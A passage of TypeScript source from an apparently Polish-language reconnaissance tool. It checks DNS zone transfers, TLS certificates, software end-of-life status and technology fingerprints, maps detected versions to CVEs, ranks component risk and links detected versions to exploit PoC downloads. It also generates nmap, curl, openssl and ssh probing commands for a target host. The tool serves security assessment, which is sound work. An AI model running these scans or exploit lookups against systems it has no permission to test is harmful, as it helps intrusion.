    } else bits.push(`cykl ${cycle.cycle}: ✅ wspierana`);
    if (cycle.latest && cmpVersion(cycle.latest, item.version) > 0) bits.push(`nowsza łatka: ${cycle.latest}`);
    eolStatus.push({ name: item.label, version: item.version, cycle: cycle.cycle ? String(cycle.cycle) : undefined, supported, eol: eolLabel, days: eolDays, latest: cycle.latest ? String(cycle.latest) : undefined });
    rows.push({ k: `${item.label} ${item.version}`, v: bits.join(" · ") });
  }
  if (rows.length) {
    facts.eolStatus = eolStatus;
    if (eolCount) addRisk(facts, `EOL×${eolCount}`);
    out.push({ title: "🗓️ End-of-Life / aktualność wersji (endoflife.date)", rows });
  }
}
async function addZoneTransferIntel(hostname: string, facts: Facts, out: Card[]): Promise<void> {
  const txt = await getText(`https://api.hackertarget.com/zonetransfer/?q=${encodeURIComponent(hostname)}`, 30000);
  if (!txt) return;
  if (/API count exceeded|valid key required|quota/i.test(txt.slice(0, 160))) return;
  const lines = txt.split(/\r?\n/).map(l => l.trim()).filter(Boolean);
  const records = lines.filter(l => !l.startsWith(";") && /^(?:\S+\s+){3,}/.test(l));
  if (!records.length) {
    if (/Transfer failed/i.test(txt)) out.push({ title: "🔐 AXFR — transfer strefy DNS", rows: [{ k: "Wynik", v: "✅ Transfer strefy odrzucony (AXFR niedostępny) — to oczekiwany, bezpieczny wynik. Brak otwartego transferu nie potwierdza jednak poprawności całej konfiguracji DNS." }] });
    return;
  }
  facts.zoneTransfer = records.slice(0, 250);
  addRisk(facts, "AXFR otwarty");
  out.push({ title: "🔐 AXFR — transfer strefy DNS", rows: [
    { k: "Wynik", v: `🔴 Otwarty transfer strefy (AXFR) — ${records.length} rekordów. Każdy może pobrać pełną listę rekordów strefy; ogranicz AXFR do zaufanych serwerów DNS (allow-transfer) i sprawdź, czy strefa nie ujawnia hostów wewnętrznych.` },
    { k: "Rekordy (próbka)", v: records.slice(0, 40).join(" · ").slice(0, 900) },
  ]});
}
async function addTlsIntel(hostname: string | undefined, ip: string, facts: Facts, out: Card[]): Promise<void> {
  const target = hostname || ip;
  const d = await getJson(`https://crt.sh/?q=${encodeURIComponent(target)}&output=json`);
  if (!Array.isArray(d) || !d.length) return;
  const certs = d.filter((x: any) => x.not_after).sort((a: any, b: any) => Date.parse(b.not_after) - Date.parse(a.not_after));
  const latest = certs[0];
  if (!latest) return;
  const names = uniq(String(latest.name_value || "").split(/\r?\n/).map((s: string) => s.trim()).filter(Boolean));
  facts.tlsLatest = { issuer: latest.issuer_name, commonName: latest.common_name, notBefore: latest.not_before, notAfter: latest.not_after, names };
  const days = daysUntil(latest.not_after);
  if (days !== undefined && days < 0) addRisk(facts, "Certyfikat wygasł");
  else if (days !== undefined && days < 21) addRisk(facts, "Certyfikat wkrótce wygasa");
  if (latest.issuer_name && !/Not Found/i.test(String(latest.issuer_name))) {
    const issuer = String(latest.issuer_name).replace(/^.*?CN=/, "").replace(/,.*$/, "");
    addTech(facts, { name: `TLS: ${issuer}`, category: "Certyfikat", source: "crt.sh" });
  }
  out.push({ title: "📜 TLS — certyfikat (crt.sh)", rows: [
    { k: "CN", v: latest.common_name || "—" },
    { k: "Wystawca", v: latest.issuer_name || "—" },
    { k: "Ważny od", v: latest.not_before || "—" },
    { k: "Ważny do", v: `${latest.not_after || "—"}${days !== undefined ? (days < 0 ? ` (wygasł ${Math.abs(days)} dni temu)` : days === 0 ? " (wygasa dziś)" : ` (wygasa za ${days} dni)`) : ""}` },
    { k: "SAN", v: names.slice(0, 30).join(", ") || "—" },
  ]});
}
function techSourceFamilies(source: string): string[] {
  const parts = source.split(" · ").map(s => s.trim()).filter(Boolean);
  const families = parts.map(part => {
    const s = part.toLowerCase();
    if (s.includes("whatweb")) return "WhatWeb";
    if (s.includes("urlscan") || s.includes("wappalyzer")) return "URLScan.io";
    if (s.includes("internetdb") || s.includes("shodan")) return "Shodan InternetDB";
    if (s.includes("cookie")) return "Nazwa cookie";
    if (/^(server|x-|via|alt-svc|banner http)/.test(s)) return "Nagłówki HTTP";
    if (s.startsWith("html")) return "HTML strony";
    if (s.includes("mx / spf") || s === "txt" || s.includes("dns https")) return "DNS / poczta";
    if (s.includes("well-known")) return "well-known";
    if (s.includes("crt.sh")) return "Certificate Transparency";
    return part;
  }).filter(part => !/^wersja z fingerprintu$/i.test(part));
  return uniq(families);
}
/** Komenda potwierdzająca wersję komponentu na żywo (banner / plik / nagłówek) — używana w dowodach i rankingu. */
function versionConfirmCommand(name: string, hostT: string): string {
  const n = name.toLowerCase();
  if (/nginx|apache|httpd|litespeed|caddy|iis|tomcat|openresty/.test(n)) return `nmap -sV -Pn -p 80,443 ${hostT} · curl -skI https://${hostT}/ | grep -iE '^server|x-powered-by' · whatweb https://${hostT}/`;
  if (/wordpress/.test(n)) return `curl -sk https://${hostT}/wp-includes/version.php 2>/dev/null | head -n 5 · curl -sk https://${hostT}/readme.html | grep -io 'Version [0-9.]*' · curl -sk https://${hostT}/wp-json/ | head -c 400`;
  if (/drupal|joomla|magento|typo3/.test(n)) return `curl -sk https://${hostT}/CHANGELOG.txt | head -n 5 · curl -sk https://${hostT}/readme.txt | head -n 10 · curl -sk https://${hostT}/core/CHANGELOG.txt | head -n 5`;
  if (/php/.test(n)) return `curl -skI https://${hostT}/ | grep -i x-powered-by · curl -sk 'https://${hostT}/?=PHPE9568F34-D428-11d2-A769-00AA001ACF42' | head -c 200`;
  if (/jquery|bootstrap|react|angular|vue|lodash|moment|express|next\.js|nuxt|axios|dompurify/.test(n)) return `curl -sk https://${hostT}/ | grep -ioE '[^"'\\'' ]*(jquery|bootstrap|react|angular|vue|lodash|moment|axios)[^"'\\'' ]*' | head -n 10 · sprawdź plik JS: curl -sk https://${hostT}/<plik.js> | head -n 5`;
  if (/openssh|openssl/.test(n)) return `openssl s_client -connect ${hostT}:443 -servername ${hostT} </dev/null 2>/dev/null | openssl x509 -noout -issuer -dates · ssh -vvv ${hostT} 2>&1 | grep -i 'remote software version'`;
  if (/mysql|maria|postgres|mongo|redis|elastic/.test(n)) return `nmap -sV -Pn -p 3306,5432,27017,6379,9200 ${hostT} · sprawdź banner usługi (bez prób zgadywania haseł)`;
  if (/django|flask|fastapi|rails|laravel|symfony|spring|struts/.test(n)) return `curl -skI https://${hostT}/ | grep -iE 'server|x-powered-by|x-runtime|x-generator|x-debug-token' · curl -sk https://${hostT}/admin/ 2>/dev/null | grep -ioE 'django|laravel|symfony|rails|spring[^<]{0,40}' | head -n 5 · sprawdź pliki CHANGELOG/readme oraz nagłówki błędów`;
  return `curl -skI https://${hostT}/ | grep -iE 'server|x-powered-by|x-generator|x-aspnet|x-runtime|via' · whatweb https://${hostT}/`;
}
function addTechnologiesCard(facts: Facts, out: Card[]): void {
  const wpAssets = [...(facts.pageInfo?.assets || []), ...(facts.pageInfo?.internalLinks || [])];
  const allAssets = uniq([...wpAssets, ...(facts.pageInfo?.externalLinks || [])]);
  const wpPlugins = new Map<string, string>();
  const wpThemes = new Map<string, string>();
  for (const asset of wpAssets) {
    const m = /\/wp-content\/(plugins|themes)\/([^/?#]+)\/[^?#]*\?(?:[^#]*&)?ver=([\w.+-]+)/i.exec(asset);
    if (!m) continue;
    const [, kind, slug, ver] = m;
    const map = kind.toLowerCase() === "plugins" ? wpPlugins : wpThemes;
    if (!map.has(slug) || cmpVersion(ver, map.get(slug)!) > 0) map.set(slug, ver);
  }
  for (const [slug, ver] of wpPlugins) addTech(facts, { name: `WP plugin: ${slug}`, version: ver, category: "Wtyczka WordPress", source: "HTML · WordPress ?ver= (wersja wtyczki)" });
  for (const [slug, ver] of wpThemes) addTech(facts, { name: `WP theme: ${slug}`, version: ver, category: "Motyw WordPress", source: "HTML · WordPress ?ver= (wersja motywu)" });
  const genericAssets = new Map<string, { version: string; source: string }>();
  for (const asset of allAssets) {
    let url: URL;
    try { url = new URL(asset, "https://example.invalid"); } catch { continue; }
    if (/\/wp-content\//i.test(url.pathname)) continue;
    const ver = url.searchParams.get("ver") || url.searchParams.get("v") || url.searchParams.get("version");
    if (!ver || !/^[\w.+-]{2,32}$/.test(ver)) continue;
    const segs = url.pathname.split("/").filter(Boolean);
    const file = segs.pop() || "";
    const base = file.replace(/\.(js|mjs|css|json|png|jpe?g|gif|svg|webp|woff2?|ttf|eot|map)$/i, "");
    if (!base) continue;
    const generic = /^(app|main|index|bundle|vendor|runtime|styles?|scripts?|chunk|polyfills?|client|server|polyfill)$/i.test(base);
    const key = generic && segs.length ? `${segs.slice(-2).join("/")}/${base}` : base;
    const prev = genericAssets.get(key);
    if (!prev || cmpVersion(ver, prev.version) > 0) genericAssets.set(key, { version: ver, source: url.pathname });
  }
  for (const [key, info] of genericAssets) addTech(facts, { name: `Asset: ${key}`, version: info.version, category: "Zasób wersjonowany", source: `HTML · parametr ?ver/?v (${info.source})` });
  const techs = (facts.technologies || []).filter(t => t.name);
  if (!techs.length) {
    out.push({ title: "🧩 Aplikacje / technologie i wersje", rows: [
      { k: "Wynik", v: "Nie udało się potwierdzić technologii. Niektóre serwery ukrywają bannery, a proxy lub fingerprint może nie zwrócić danych." },
      { k: "Co sprawdzono", v: "Nagłówki HTTP, fingerprint WhatWeb, cookies, dane CPE z InternetDB oraz wybrane rekordy i pliki publiczne." },
    ] });
    return;
  }
  const byCat = new Map<string, Tech[]>();
  const byName = new Map<string, Tech[]>();
  for (const t of techs) {
    const category = t.category || "Inne";
    if (!byCat.has(category)) byCat.set(category, []);
    byCat.get(category)!.push(t);
    const key = t.name.toLowerCase();
    if (!byName.has(key)) byName.set(key, []);
    byName.get(key)!.push(t);
  }
  const fmt = (t: Tech) => `${t.name}${t.version ? ` ${t.version}` : ""}`;
  const namesCount = byName.size;
  const namesWithVersion = Array.from(byName.values()).filter(group => group.some(t => t.version)).length;
  const rows: Row[] = [
    { k: "Wynik skanowania", v: `${namesCount} różnych produktów / usług · wersję odczytano dla ${namesWithVersion}` },
    { k: "Zakres", v: "Sprawdzono publiczne bannery i nagłówki HTTP, fingerprint WhatWeb, nazwy cookies, katalog CPE z Shodan InternetDB oraz wybrane rekordy DNS i pliki publiczne. CPE to standardowy identyfikator produktu; wpis z katalogu nie oznacza, że wersja jest obecnie aktywna." },
    { k: "Jak interpretować", v: "„Wersja odczytana” oznacza, że źródło podało numer wprost. „Sygnał pośredni” wskazuje fingerprint lub nazwę cookie. Serwer może ukrywać albo zmieniać te dane; wykrycie nie potwierdza podatności." },
  ];
  const sourceFamilies = new Map<string, number>();
  for (const tech of techs) for (const family of techSourceFamilies(tech.source || "")) sourceFamilies.set(family, (sourceFamilies.get(family) || 0) + 1);
  if (sourceFamilies.size) rows.push({ k: "Źródła wykryć", v: Array.from(sourceFamilies.entries()).sort((a, b) => b[1] - a[1]).map(([family, count]) => `${family}: ${count}`).join("\n") + "\nWięcej niezależnych źródeł zwykle zwiększa pewność, ale wynik nadal jest fingerprintem, a nie dowodem działania produktu." });
  const versionedProducts: string[] = [];
  const withoutVersion: string[] = [];
  for (const group of Array.from(byName.values()).sort((a, b) => a[0].name.localeCompare(b[0].name))) {
    const versions = uniq(group.map(t => t.version).filter(Boolean) as string[]);
    if (versions.length) {
      const families = uniq(group.flatMap(t => techSourceFamilies(t.source || "")));
      versionedProducts.push(`${group[0].name} ${versions.join(" / ")} · ${families.join(", ") || "źródło nieopisane"}`);
    } else withoutVersion.push(group[0].name);
  }
  if (versionedProducts.length) rows.push({ k: "Produkty z wersją (priorytet CVE/EOL)", v: versionedProducts.slice(0, 40).join("\n") + (versionedProducts.length > 40 ? `\n… oraz ${versionedProducts.length - 40} dalszych` : "") });
  {
    const proofHost = facts.hostname || facts.ip || "<host>";
    const evidenceLines: string[] = [];
    for (const group of Array.from(byName.values()).sort((a, b) => a[0].name.localeCompare(b[0].name))) {
      const versioned = group.filter(t => t.version);
      const versions = uniq(versioned.map(t => t.version as string));
      if (!versions.length) continue;
      const families = uniq(versioned.flatMap(t => techSourceFamilies(t.source || "")));
      const confidence = families.length >= 2 ? `wysoka — wersja + ${families.length} niezależne źródła` : "średnia — wersja z jednego źródła, potwierdź na żywo";
      const proofs = uniq(versioned.map(t => `${t.source || "źródło nieopisane"}${t.version ? ` → ${t.version}` : ""}`)).slice(0, 3);
      evidenceLines.push(`<b>${esc(group[0].name)} ${esc(versions.join(" / "))}</b> — pewność: ${esc(confidence)}<br>&nbsp;&nbsp;📚 dowód: ${esc(proofs.join(" | ").slice(0, 260))}<br>&nbsp;&nbsp;⌨️ <code>${esc(versionConfirmCommand(group[0].name, proofHost))}</code>`);
      if (evidenceLines.length >= 20) break;
    }
    if (evidenceLines.length) rows.push({ k: "🔎 Dowód wersji i pewność — źródła, poszlaki, komenda potwierdzająca", v: `Wersje poniżej pochodzą z danych pasywnych. Przy ≥2 niezależnych źródłach (np. nagłówek + WhatWeb/HTML/URLScan) pewność jest wysoka; przy jednym źródle najpierw potwierdź wersję, potem dopasowuj CVE/EOL/PoC.<br>${evidenceLines.join("<br>")}`, html: true });
  }
  if (withoutVersion.length) rows.push({ k: "Produkty bez ujawnionej wersji", v: `${withoutVersion.slice(0, 30).join(", ")}${withoutVersion.length > 30 ? " …" : ""}\nBrak numeru wersji nie oznacza, że produkt jest aktualny. Sprawdź changelog, endoflife.date i CVE dla potwierdzonej wersji.` });
  if (wpPlugins.size || wpThemes.size) {
    const lines = [
      ...Array.from(wpPlugins.entries()).map(([slug, ver]) => `wtyczka ${slug}: ${ver}`),
      ...Array.from(wpThemes.entries()).map(([slug, ver]) => `motyw ${slug}: ${ver}`),
    ];
    rows.push({ k: "WordPress — wtyczki / motywy (?ver=)", v: `${lines.join("\n")}\nWersje pochodzą z parametru ?ver= w zasobach HTML. To silny sygnał, ale administrator może go nadpisać lub ukryć; potwierdź przez /wp-content/.../readme.txt lub aktywny skan.` });
  }
  if (facts.wpChecks?.length) {
    const outdatedWp = facts.wpChecks.filter(c => c.outdated);
    rows.push({ k: "WordPress — aktualność wg wordpress.org", v: `${facts.wpChecks.length} sprawdzonych komponentów · nieaktualne: ${outdatedWp.length}\n${facts.wpChecks.map(c => `${c.kind === "plugin" ? "wtyczka" : "motyw"} ${c.slug}: wykryta ${c.detected}${c.latest ? ` · najnowsza ${c.latest}` : ""}${c.outdated ? " 🔴" : c.outdated === false ? " ✅" : ""}${c.lastUpdated ? ` · aktualizacja ${c.lastUpdated}` : ""}`).join("\n")}${outdatedWp.length ? `\nNieaktualne komponenty to częsty wektor wejścia (CVE w wtyczkach). Zaktualizuj je i sprawdź podatności w WPScan/NVD.` : ""}` });
  }
  if (facts.eolStatus?.length) {
    const eolList = facts.eolStatus.filter(e => !e.supported);
    rows.push({ k: "End-of-Life / aktualność (endoflife.date)", v: `${facts.eolStatus.length} produktów z wersją sprawdzonych · po EOL: ${eolList.length}\n${facts.eolStatus.map(e => `${e.name} ${e.version}${e.cycle ? ` (cykl ${e.cycle})` : ""}: ${e.supported ? "✅ wspierany" : `🔴 EOL${e.eol ? ` od ${e.eol}` : ""}`}${e.days !== undefined && e.days >= 0 && !e.supported ? ` (za ${e.days} dni)` : ""}${e.latest ? ` · najnowsza łatka ${e.latest}` : ""}`).join("\n")}${eolList.length ? `\n${eolList.map(e => `${e.name} ${e.version}`).join(", ")} — nie otrzymuje już poprawek bezpieczeństwa; zaplanuj migrację lub aktualizację.` : ""}` });
  }
  if (genericAssets.size) {
    const lines = Array.from(genericAssets.entries()).map(([key, info]) => `${key}: ${info.version} (${info.source})`);
    rows.push({ k: "Zasoby z parametrem wersji (?ver=/?v)", v: `${lines.slice(0, 30).join("\n")}${lines.length > 30 ? `\n… oraz ${lines.length - 30} dalszych` : ""}\nParametr cache-busting może zawierać wersję biblioteki lub aplikacji, ale bywa też losowy/hashowany. Traktuj jako wskazówkę, nie pewnik.` });
  }
  const confidence = { high: 0, medium: 0, low: 0 };
  for (const group of byName.values()) {
    const families = uniq(group.flatMap(t => techSourceFamilies(t.source || "")));
    const hasVersion = group.some(t => t.version);
    if (hasVersion && families.length >= 2) confidence.high++;
    else if (hasVersion || families.length >= 2) confidence.medium++;
    else confidence.low++;
  }
  rows.push({ k: "Pewność wykryć", v: `wysoka: ${confidence.high} (wersja + ≥2 niezależne źródła) · średnia: ${confidence.medium} (wersja lub ≥2 źródła) · niska: ${confidence.low} (pojedynczy fingerprint)\nPewność opisuje jakość fingerprintu, nie bezpieczeństwo produktu.` });
  const cpeMappings: string[] = [];
  for (const group of byName.values()) {
    const tech = group.find(t => t.version);
    if (!tech?.version) continue;
    const cpe = TECH_TO_CPE[tech.name.toLowerCase()];
    if (!cpe) continue;
    const query = `${tech.name} ${tech.version}`;
    cpeMappings.push(`${tech.name} ${tech.version} → ${cpe}`);
  }
  if (cpeMappings.length) rows.push({ k: "CPE → NVD (weryfikacja CVE)", v: `${uniq(cpeMappings).join("\n")}\nMapowanie CPE jest heurystyczne (nazwa → vendor:product); wersję trzeba potwierdzić, zanim uznasz CVE za dotyczące celu.`, html: true });
  const techCveLines: string[] = [];
  for (const group of byName.values()) {
    const tech = group.find(t => t.version);
    if (!tech?.version) continue;
    const pair = TECH_TO_CPE[tech.name.toLowerCase()];
    if (!pair) continue;
    const [vendor, product] = pair.split(":");
    const prefix = `cpe:2.3:a:${vendor}:${product}:`;
    const entries = Object.entries(facts.cpeCves || {}).filter(([key]) => key.startsWith(prefix));
    const ids = uniq(entries.flatMap(([, list]) => list));
    techCveLines.push(`${tech.name} ${tech.version}${ids.length ? ` — ${ids.length} CVE: ${ids.slice(0, 10).join(", ")}${ids.length > 10 ? " …" : ""}` : " — brak dopasowań CPE/CVE w tej sesji"}\n   ${ids.length ? "zweryfikowane pobrania exploitów do tych CVE: karta Attack surface → Podatności i exploity" : "brak CVE dla tej wersji w tej sesji"}`);
  }
  if (techCveLines.length) rows.push({ k: "Technologie ↔ CVE (mapowanie CPE)", v: `${uniq(techCveLines).join("\n")}\nPuste dopasowanie nie oznacza braku podatności — NVD może nie mieć wpisu lub wersja może być błędnie wykryta.`, html: true });
  const layers: Array<[string, string[]]> = [
    ["Edge / CDN / WAF", ["CDN / edge", "WAF / CDN", "Hosting", "Hosting / CDN", "Hosting / platforma"]],
    ["Serwer / runtime", ["Serwer WWW", "Serwer WWW / .NET", "Serwer WWW / cache", "Aplikacja / WSGI", "Aplikacja / ASGI", "Język / runtime", "Framework .NET", "Framework Ruby", "Framework Python", "Framework PHP", "Framework Node.js"]],
    ["CMS / platforma / e-commerce", ["CMS", "CMS / headless", "Platforma e-commerce", "Platforma", "Wtyczka WordPress", "Motyw WordPress"]],
    ["Frontend / biblioteki", ["Framework JS", "Biblioteka JS", "Biblioteka CSS", "Narzędzie frontend", "Wizualizacja"]],
    ["Analityka / marketing / płatności", ["Analityka", "Analityka / tag manager", "Reklama", "Reklama / konwersje", "Marketing / CRM", "Płatności", "Obsługa klienta", "Monitoring", "Monitoring błędów", "Zgody cookies"]],
  ];
  const layerLines = layers.map(([label, cats]) => {
    const names = uniq(techs.filter(t => cats.includes(t.category || "")).map(fmt));
    return names.length ? `${label} (${names.length}): ${names.slice(0, 18).join(", ")}${names.length > 18 ? " …" : ""}` : "";
  }).filter(Boolean);
  if (layerLines.length) rows.push({ k: "Stos technologiczny wg warstw", v: layerLines.join("\n") });
  const attackTech = uniq(techs.filter(t => ["Serwer WWW", "CMS", "Platforma e-commerce", "Framework PHP", "Framework .NET", "Framework JS", "Język / runtime", "Aplikacja / Java", "Aplikacja / Python", "Aplikacja / WSGI", "Aplikacja / ASGI"].includes(t.category || "") || /wordpress|drupal|joomla|magento|tomcat|jenkins|gitlab|exchange|sharepoint/i.test(t.name)).map(t => `${t.name}${t.version ? ` ${t.version}` : ""}`));
  if (attackTech.length) rows.push({ k: "🎯 Technologie o największym znaczeniu dla ataku", v: `${attackTech.slice(0, 30).join(", ")}${attackTech.length > 30 ? " …" : ""}\nNajpierw potwierdź wersje tych komponentów (banner + plik readme/changelog), potem sprawdź CVE/EOL i dopiero testuj nieinwazyjnie.` });
  {
    const techInterp: string[] = [];
    if (techs.some(t => /wordpress/i.test(t.name))) techInterp.push("WordPress: ryzyko częściej siedzi w wtyczkach i motywach niż w samym core — priorytet to aktualność komponentów (karta WordPress) i CVE per wtyczka, nie sam banner WP.");
    if (techs.some(t => t.category === "Serwer WWW")) techInterp.push("Serwer webowy: wersja z bannera to hipoteza (WAF/proxy może ją ukrywać lub fałszować) — potwierdź ją nmap -sV oraz nagłówkami, dopiero potem dopasowuj CVE/EOL.");
    if (techs.some(t => t.category === "Frontend / biblioteki" || t.category === "Framework JS")) techInterp.push("Frontend/biblioteki JS: przestarzała biblioteka z wersją w nazwie pliku to częsty wektor XSS — zweryfikuj retire.js i CVE per biblioteka.");
    if (techs.some(t => /java|tomcat|struts|spring/i.test(t.name))) techInterp.push("Stos Java: deserializacja i frameworki (Struts/Spring) to klasyczne wektory RCE — wersję potwierdzaj plikami aplikacji (np. WAR), nie tylko bannerem serwera.");
    if (techs.some(t => /postgres|mysql|maria|mongo|redis|elastic/i.test(t.name))) techInterp.push("Bazy danych w stosie: wersję bannera zestaw z CVE i EOL gałęzi (nmap -sV); publiczny port bazy bez uwierzytelniania to finding krytyczny niezależnie od wersji.");
    if (techInterp.length) rows.push({ k: "🧭 Interpretacja stosu (pentester)", v: techInterp.map(line => `• ${line}`).join("\n") });
  }
  {
    const noVerTechs = uniq(techs.filter(t => !t.version).map(t => t.name));
    if (noVerTechs.length) rows.push({ k: "Produkty bez wersji — jak je zweryfikować", v: `${noVerTechs.slice(0, 10).join(", ")}${noVerTechs.length > 10 ? " …" : ""}\nBrak numeru wersji w bannerze nie znaczy, że komponent jest aktualny: sprawdź plik wersji/readme/changelog (np. readme.txt WordPressa, nagłówek pliku JS) albo odpowiedź błędu z wersją, dopiero potem dopasowuj CVE/EOL.` });
  }
  const verificationOrder = [
    "1. Potwierdź produkt i wersję drugim źródłem (nagłówek + HTML/cookie/plik readme).",
    "2. Sprawdź, czy wersja nie jest ukryta/zafałszowana przez WAF lub proxy.",
    "3. Dla potwierdzonej wersji sprawdź CVE w NVD/CVE.org oraz endoflife.date.",
    "4. Zweryfikuj podatność nieinwazyjnie (wersja z bannera nie jest równoznaczna z exploitowalnością).",
    "5. Dopiero potem testuj w środowisku z uprawnieniami (burp/nuclei/nmap NSE).",
  ];
  rows.push({ k: "Kolejność weryfikacji", v: verificationOrder.join("\n") });
  for (const [category, list] of Array.from(byCat.entries()).sort((a, b) => a[0].localeCompare(b[0]))) {
    rows.push({ k: `${category} (${list.length})`, v: uniq(list.map(fmt)).sort().join("\n") });
  }
  if (facts.portDetails?.length) {
    rows.push({ k: "Usługi sugerowane przez porty", v: `${facts.portDetails.slice(0, 20).map(port => `${port.port}/tcp · ${port.service}`).join("\n")}\nTo typowe skojarzenia numerów portów z usługami z danych Shodan; nie potwierdzają produktu ani wersji działającej na porcie.` });
  }
  const conflicting = Array.from(byName.values()).filter(group => uniq(group.map(t => t.version).filter(Boolean) as string[]).length > 1);
  if (conflicting.length) {
    rows.push({ k: "Różne wersje w źródłach", v: conflicting.map(group => `${group[0].name}: ${group.filter(t => t.version).map(t => `${t.version} [${techSourceFamilies(t.source || "").join(", ") || "źródło nieopisane"}]`).join(" · ")}`).join("\n") });
  }
  const evidence = techs.slice(0, 60).map(t => {
    const families = techSourceFamilies(t.source || "");
    const quality = t.version ? "wersja odczytana" : families.includes("Nazwa cookie") ? "wskazówka z cookie" : families.includes("DNS / poczta") ? "wskazówka z DNS" : families.includes("HTML strony") ? "sygnał z HTML" : families.includes("Shodan InternetDB") ? "katalogowy fingerprint CPE" : "fingerprint";
    const proof = (t.source || "").split(" · ").map(source => source.trim().slice(0, 120)).filter(Boolean).join(" | ");
    return `${fmt(t)} · ${quality} · ${families.join(", ") || "źródło nieopisane"}${proof ? ` · dowód: ${proof}` : ""}`;
  });
  rows.push({ k: "Dowody dla wykryć", v: evidence.join("\n") + (techs.length > evidence.length ? `\n… oraz ${techs.length - evidence.length} dalszych wpisów` : "") });
  { const verExploits = appVersionExploitHtml(facts, 15); if (verExploits) rows.push({ k: "🧨 Exploity i wyszukiwarki payloadów dla wykrytych wersji (pobrania + źródła)", v: verExploits, html: true }); }
  {
    const hostT = facts.hostname || facts.ip || "<host>";
    const rank = Array.from(byName.values()).map(group => {
      const tech = group.find(t => t.version) || group[0];
      const ids = techCveIds(facts, tech);
      const verPoC = (facts.versionExploits?.[`${tech.name} ${tech.version || ""}`.toLowerCase()] || []).length;
      const cvePoC = ids.reduce((n, id) => n + (facts.exploitPoCs?.[id.toUpperCase()]?.length || 0), 0);
      const eol = (facts.eolStatus || []).find(e => e.name.toLowerCase() === tech.name.toLowerCase() && (!tech.version || e.version === tech.version));
      const wpStale = (facts.wpChecks || []).filter(w => w.outdated && (tech.name.toLowerCase().includes(w.slug.toLowerCase()) || (w.kind === "plugin" && tech.name.toLowerCase().includes("plugin")))).length;
      const score = (eol && !eol.supported ? 40 : 0) + ids.reduce((n, id) => { const m = (facts.cveDetails || []).find(c => c.id.toUpperCase() === id.toUpperCase()); return n + (m?.kev ? 30 : (m?.cvss || 0) >= 9 ? 20 : (m?.cvss || 0) >= 7 ? 10 : 2); }, 0) + Math.min(25, verPoC * 8) + Math.min(15, cvePoC * 5) + (wpStale ? 15 : 0) + (tech.version ? 0 : 3);
      const flags = [
        eol && !eol.supported ? `🔴 EOL${eol.eol ? ` od ${eol.eol}` : ""}` : eol ? "✅ wspierany" : "",
        ids.length ? `${ids.length} CVE${ids.some(id => (facts.cveDetails || []).find(c => c.id.toUpperCase() === id.toUpperCase())?.kev) ? " (KEV)" : ""}` : "",
        verPoC ? `${verPoC} PoC dla wersji` : "",
        cvePoC ? `${cvePoC} PoC dla CVE` : "",
        wpStale ? `${wpStale} nieaktualnych komponentów WP` : "",
        tech.version ? "" : "wersja nieujawniona",
      ].filter(Boolean);
      return { name: tech.name, version: tech.version, score, flags, ids };
    }).sort((a, b) => b.score - a.score || a.name.localeCompare(b.name));
    if (rank.length) rows.push({ k: "🔥 Ranking ryzyka komponentów (EOL + CVE/KEV + gotowe PoC + nieaktualne WP)", v: rank.slice(0, 20).map((r, i) => `${i + 1}. ${r.name}${r.version ? ` ${r.version}` : ""} — wynik ${r.score}\n   ${r.flags.join(" · ") || "brak sygnałów ryzyka w tej sesji (nadal potwierdź wersję)"}`).join("\n") });
    const confirmLines = rank.slice(0, 15).map(r => `• ${r.name}${r.version ? ` ${r.version}` : ""}: ${versionConfirmCommand(r.name, hostT)}`);
    if (confirmLines.length) rows.push({ k: "⌨️ Potwierdzenie wersji per technologia (banner / plik / nagłówek)", v: confirmLines.join("\n") + "\nWersja z bannera to hipoteza — potwierdź ją co najmniej dwoma niezależnymi źródłami, zanim dopasujesz CVE/EOL." });
    const matrix = exploitMatrixHtml(facts, 12);
    if (matrix) rows.push({ k: "🧨 Exploit matrix — komponent/wersja → CVE → gotowe pobrania PoC → wyszukiwarki", v: matrix, html: true });
  }
  out.push({ title: "🧩 Aplikacje / technologie i wersje", rows });
}
function buildSummary(f: Facts, live = false): Card | null {
  const rows: Row[] = [];
  const add = (k: string, v: unknown) => { if (v === undefined || v === null || v === "") return; rows.push({ k, v: String(v) }); };
  add("IP", f.ip);
  add("Domena / host", f.hostname);
  add("Domena bazowa", f.baseDomain && f.baseDomain !== f.hostname ? f.baseDomain : undefined);
  add("PTR", f.ptr);
  const cv = consensus(f._countryVotes);
  if (cv.top) {
    let s = `${countryLabel(cv.top)} (${cv.count}/${cv.total})`;
    const others = cv.others.filter(([, c]) => c >= 2);
    if (others.length) s += ` — inne: ${others.slice(0, 2).map(([k, c]) => `${k}(${c})`).join(", ")}`;
    add("Kraj", s);
  } else add("Kraj", countryLabel(f.countryCode, f.country) || f.country);
  add("Kontynent", f.continent);
  add("Miasto", f.city);
  add("Region", f.region);
  add("Lat/Lon", f.lat != null && f.lon != null ? `${f.lat}, ${f.lon}` : undefined);
  add("Strefa czasowa", f.timezone);
  const av = consensus(f._asnVotes);
  if (av.top) {
    let s = `AS${av.top} (${av.count}/${av.total})`;
    const others = av.others.filter(([, c]) => c >= 2);
    if (others.length) s += ` — inne: ${others.slice(0, 2).map(([k, c]) => `AS${k}(${c})`).join(", ")}`;
    add("ASN", s);
  } else add("ASN", f.asn);
  add("Operator", f.asnName || f.peeringName || f.org);
  add("ISP", f.isp && f.isp !== f.asnName ? f.isp : undefined);
  add("Prefix", f.prefix || f.networkCidr);
  add("BGP — originy / MOAS", f.bgpOrigins?.length ? `${f.bgpOrigins.join(", ")}${f.bgpMoas ? " · ⚠️ MOAS" : ""}${f.bgpOriginChanges ? ` · zmiany: ${f.bgpOriginChanges}` : ""}` : undefined);
  add("RIR", f.rir);
  add("Typ sieci", detectNetworkType(f));
  add("Dostawca chmury", detectCloudProvider(f));
  add("Zakres IP", f.ipRangeStart && f.ipRangeEnd ? `${f.ipRangeStart} – ${f.ipRangeEnd}` : undefined);
  add("Abuse", (f.abuse || []).join(", "));
  const riskBits: string[] = [...(f.risk || [])];
  if (f.riskScore !== undefined) {
    const n = Math.min(10, Math.max(0, Math.round(f.riskScore / 10)));
    riskBits.push(`${f.riskScore}/100 ${"█".repeat(n)}${"░".repeat(10 - n)}`);
  }
  add("Ryzyko", riskBits.join(" · "));
  add("Blacklisty", f.dnsblListed?.length ? `🔴 ${f.dnsblListed.length} (${f.dnsblListed.slice(0, 3).join(", ")}${f.dnsblListed.length > 3 ? "…" : ""})` : live && !f.dnsblCounts ? undefined : "✅ brak");
  add("Indeks DNSBL", f.dnsblScore !== undefined ? `${f.dnsblScore}/100 (0 = brak wpisów, 100 = bardzo wysokie ryzyko)` : undefined);
